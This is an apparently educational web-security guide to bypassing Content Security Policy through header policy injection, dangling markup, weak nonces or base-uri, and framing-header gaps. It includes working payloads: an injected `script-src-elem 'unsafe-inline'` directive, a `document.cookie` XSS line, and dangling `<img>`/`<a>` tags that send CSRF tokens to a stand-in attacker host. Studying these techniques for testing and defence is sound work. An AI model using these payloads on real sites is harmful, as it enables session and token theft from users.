# CSP Bypass Techniques — Policy Injection, Dangling Markup, and Frame-Ancestors

## Overview

CSP bypassed via policy injection when user-controlled input reflected into `Content-Security-Policy` header, allowing attacker to append directives overriding restrictions. When script exec fully blocked, dangling markup enables passive exfil by leveraging unclosed HTML attributes that include subsequent page content in outbound requests. Separate class: `frame-ancestors` vs `X-Frame-Options` behavioral differences leaving pages unprotected in modern browsers.

## Indicators of Vulnerability

- Query param value (e.g., in `report-uri`) reflected verbatim into CSP header
- Reflected param not sanitized — semicolons and spaces pass through
- XSS injection point on page where `img-src` permits requests to external origins
- Page uses `X-Frame-Options: ALLOW-FROM` (silently ignored by modern browsers)
- Inline scripts blocked by `script-src` but no `script-src-elem` explicitly set

---

## Part 1 — CSP Policy Injection via Reflected Header Parameter

### Step 1 — Identify Reflected Parameter

```bash
curl -si "https://target.example.com/?param=MARKER" | grep -i content-security-policy
```

### Step 2 — Confirm Unsanitized Reflection

```bash
curl -si "https://target.example.com/?param=test%3Btest" | grep -i content-security-policy
# "test;test" in output = unsanitized
```

### Step 3 — Inject New Directive

```
GET /?parameter=https://attacker.example.com/report;script-src-elem 'unsafe-inline' HTTP/1.1
Host: target.example.com
```

Resulting CSP:
```
Content-Security-Policy: ...; report-uri https://attacker.example.com/report;script-src-elem 'unsafe-inline'
```

### Step 4 — Deliver Inline XSS Payload

```html
<script>alert(document.cookie)</script>
```

**Why `script-src-elem` not `script-src`:** Browsers treat first occurrence of same directive as authoritative. `script-src-elem` distinct directive controlling `<script>` elements, *overrides* `script-src` for element-level enforcement in Chrome. **Scope:** Chrome-specific.

---

## Part 2 — Dangling Markup Attack Against Strict CSP

**Precondition:** XSS injection point exists but CSP blocks all script exec. `img-src` allows external.

### Step 1 — Find injection point before sensitive data

### Step 2 — Inject Dangling Markup

```html
<!-- Attribute value never closed; parser reads forward until next single-quote -->
<img src='https://attacker.example.com/log?data=
```

### Step 3 — Capture Exfiltrated Data

```
GET /log?data=%0A<input+type="hidden"+name="csrf"+value="AbCdEf1234" HTTP/1.1
Host: attacker.example.com
```

### Anchor-Based Variant

```html
<!-- Requires victim click -->
<a href='https://attacker.example.com/log?data=
```

Chrome blocks requests with raw newlines/angle brackets; anchor-tag variant exempt.

---

## Example Requests and Responses

```http
# POLICY INJECTION
GET /?report_uri=https://attacker.example.com/csp;script-src-elem%20'unsafe-inline' HTTP/1.1
Host: target.example.com

HTTP/1.1 200 OK
Content-Security-Policy: default-src 'self'; script-src 'nonce-r4nd0m'; report-uri https://attacker.example.com/csp;script-src-elem 'unsafe-inline'

---

# DANGLING MARKUP
GET /profile?name=<img+src='https://attacker.example.com/steal?d= HTTP/1.1
Host: target.example.com

# Attacker receives:
GET /steal?d=%0A%20%20%3Cform%3E%0A...%3Cinput+type%3D%22hidden%22+name%3D%22csrf%22+value%3D%22AbCdEfGh1234567890%22 HTTP/1.1
Host: attacker.example.com
```

## Validation

**CONFIRM (Policy Injection):** Inject benign directive (e.g., `;img-src *`), verify in response header.

**EXPLOIT (Policy Injection):** Inject `script-src-elem 'unsafe-inline'`, deliver inline XSS.

**CONFIRM (Dangling Markup):** Inject `<img src='https://attacker.example.com/test?d=`, verify incoming request on attacker server.

---

## CSP Directive Reference

| Directive | Controls |
|-----------|----------|
| `script-src` | Origins/nonces/hashes for scripts |
| `script-src-elem` | `<script>` elements (overrides `script-src` when present, Chrome) |
| `img-src` | Image origins |
| `frame-ancestors` | Which origins may embed this page |
| `report-uri` | CSP violation report destination |
| `default-src` | Fallback for any fetch directive not explicitly set |

## Nonce- and Hash-Based CSP

```
Content-Security-Policy: script-src 'nonce-r4nd0mV4lu3'
<script nonce="r4nd0mV4lu3">...</script>
```

**Bypass conditions:**
- Nonce predictable or reused
- Attacker can inject into element carrying valid nonce
- `base-uri` unrestricted + scripts load via relative paths → `<base href="https://attacker.example.com/">`

## `frame-ancestors` vs X-Frame-Options

| Feature | `frame-ancestors` (CSP) | `X-Frame-Options` |
|---------|------------------------|-------------------|
| Values | `'none'`, `'self'`, specific origins, wildcards | `DENY`, `SAMEORIGIN`, `ALLOW-FROM` (deprecated) |
| Multiple origins | Supported | Not supported |
| `<meta>` delivery | Not supported | Not supported |

**`ALLOW-FROM` silently ignored** by modern browsers. Pages relying on it have **no effective framing restriction**.

```
frame-ancestors 'none'
frame-ancestors 'self'
frame-ancestors 'self' https://trusted.com https://*.partner.com
```

## Key Takeaways

- User input reflected into CSP header without sanitization → `script-src-elem 'unsafe-inline'` overrides `script-src` restrictions in Chrome.
- Dangling markup enables passive exfil (CSRF token theft) without script exec, as long as `img-src` permits external requests.
- `X-Frame-Options: ALLOW-FROM` = no clickjacking protection in modern browsers.
- `frame-ancestors` must appear in HTTP response header — cannot be delivered via `<meta>`.
- Nonce-based CSP defeated when static, reused, or `base-uri` unrestricted w/ relative script paths.
